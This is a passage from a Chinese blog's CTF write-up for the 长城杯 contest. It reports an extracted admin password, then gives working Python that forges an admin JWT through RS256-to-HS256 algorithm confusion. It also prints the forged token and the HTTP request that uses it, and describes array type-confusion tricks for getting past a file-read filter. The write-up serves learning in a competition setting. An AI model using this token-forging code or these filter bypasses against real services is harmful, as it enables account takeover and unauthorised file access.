                print(f"位置 {pos}: {char}")
                break

print(f"\n[完成] Admin 密码: {password}")
```

**最终结果**：

```
Admin 密码: qCYE7LtfJZId
```

然后我们可以JWT算法混淆攻击，通过admin账号登录,访问 `/viewlog` 获取 `system.log`：拿到了公钥：
![image](/images/%E9%95%BF%E5%9F%8E%E6%9D%AF/deprecated.png)

```
-----BEGIN PUBLIC KEY-----
MIGfMA0GCSqGSIb3DQEBAQUAA4GNADCBiQKBgQDQGnnHnxeXqqz4gnBZapIpLdwr
dO1hVXr7TPQGzo0qWzzZc8JtNVKII/YJr+DeN1QwuafS5xJLhU11kc0a6E78YzW6
AxTzEBpodWJkAlv851KcYVsDvslXoRc5NxCxR9pAGAcbuPwPz806Tk0QtOTkIPRx
kt51mQ1LNv6uZdMG6wIDAQAB
-----END PUBLIC KEY-----
```

JWT 由三部分组成：`Header.Payload.Signature`

**正常流程**（RS256）：

1. Header: `{"alg":"RS256","typ":"JWT"}`
2. 使用私钥签名
3. 使用公钥验证

**攻击流程**（HS256）：

1. Header: `{"alg":"HS256","typ":"JWT"}`
2. 使用**公钥作为对称密钥**签名
3. 服务器验证时允许 HS256，用同一个公钥验证 → 成功！

然后就可以伪造更高权限的 JWT 了：

```
import base64
import hmac
import hashlib
import json

PUBLIC_KEY = b"""-----BEGIN PUBLIC KEY-----
MIGfMA0GCSqGSIb3DQEBAQUAA4GNADCBiQKBgQDQGnnHnxeXqqz4gnBZapIpLdwr
dO1hVXr7TPQGzo0qWzzZc8JtNVKII/YJr+DeN1QwuafS5xJLhU11kc0a6E78YzW6
AxTzEBpodWJkAlv851KcYVsDvslXoRc5NxCxR9pAGAcbuPwPz806Tk0QtOTkIPRx
kt51mQ1LNv6uZdMG6wIDAQAB
-----END PUBLIC KEY-----
"""

def base64url_encode(data):
    if isinstance(data, str):
        data = data.encode()
    return base64.urlsafe_b64encode(data).rstrip(b'=').decode()

# Header
header = {"alg": "HS256", "typ": "JWT"}
header_b64 = base64url_encode(json.dumps(header, separators=(',', ':')))

# Payload - 设置高权限
payload = {
    "username": "admin",
    "priviledge": "File-Priviledged-User"  # 注意拼写
}
payload_b64 = base64url_encode(json.dumps(payload, separators=(',', ':')))

# Signature - 用公钥作为 HS256 密钥
message = f"{header_b64}.{payload_b64}".encode()
signature = hmac.new(PUBLIC_KEY, message, hashlib.sha256).digest()
signature_b64 = base64url_encode(signature)

forged_token = f"{header_b64}.{payload_b64}.{signature_b64}"
print(forged_token)
```

**注意**：公钥需要包含完整的 PEM 格式，包括换行符 `\n`！

**伪造的 Token**：

```
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6ImFkbWluIiwicHJpdmlsZWRnZSI6IkZpbGUtUHJpdmlsZWRnZWQtVXNlciJ9.b-9_6Lnvk0CtXiZGHk0-bElZJxUocpqc9qftOr87xYA
```

**3. 使用伪造的 Token**

```
GET /checkfile?file=system.log HTTP/1.1
Host: eci-2zei5btku9fojn8bfmf6.cloudeci1.ichunqiu.com:8080
Cookie: session=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6ImFkbWluIiwicHJpdmlsZWRnZSI6IkZpbGUtUHJpdmlsZWRnZWQtVXNlciJ9.b-9_6Lnvk0CtXiZGHk0-bElZJxUocpqc9qftOr87xYA
```

**成功！** 可以读取 `system.log` 文件。

---

按道理来说，**之后就是绕过文件读取限制，拿到 flag 了**。可是当时赛事时间已经不够，这道题没有拿分。

**限制**：

- 文件必须是 `.log` 后缀
- 不能包含 `/`、`..`、空格
- 文件名长度 <= 10

预期解答大概是：

**1. 数组类型混淆**

当 `file` 是数组时：

```
file = ['.', 'log']
file.indexOf('.') === 0  // 找到元素 '.'
file.slice(1) === ['log']
['log'] == 'log'  // toString() => 'log' == 'log' => true ✓

file.includes('/') === false  // 数组没有元素 '/'
file.includes('..') === false
```

测试：

```
GET /checkfile?file[0]=.&file[1]=log
→ "An error occured!" (allowedFile 通过，但 ./.,log 文件不存在)
```

**2. 路径拼接测试**

```
file = ['/flag.log', '.', 'log']
indexOf('.') = 1
slice(2) = ['log']
['log'] == 'log' ✓

'./' + ['/flag.log', '.', 'log'] = './/flag.log,.,log'
→ 文件名变成了 "/flag.log,.,log" (逗号问题)
```

**3. 暴力枚举文件名**

尝试了各种可能的 `.log` 文件：

- `flag.log`, `f.log`, `a.log` 等单字符
- `fl.log`, `fg.log` 等双字符
- `ctf.log`, `key.log`, `secret.log` 等常见名

均未找到 flag 文件。

应该返回 SQL 注入的 feedback 页面，去获取更多信息的。

---

长城杯不愧是全国性质的网络安全赛事，含金量很高，题目质量也很高，也学会了好多好多东西……
最大的收获还是：
**网络安全还是太难了！！！**

也希望下一次参加此类比赛不会被打的落花流水吧……

---

[上一篇  Week 9 -「铸剑杯」记忆](/blog/weekly9)   [下一篇   Weekly 10 - 我的理想生活](/blog/weekly10)

---

昵称\*

邮箱\*

网站

0  / 2000

![image]()  管理员 登出

取消

发送

正在加载评论...

 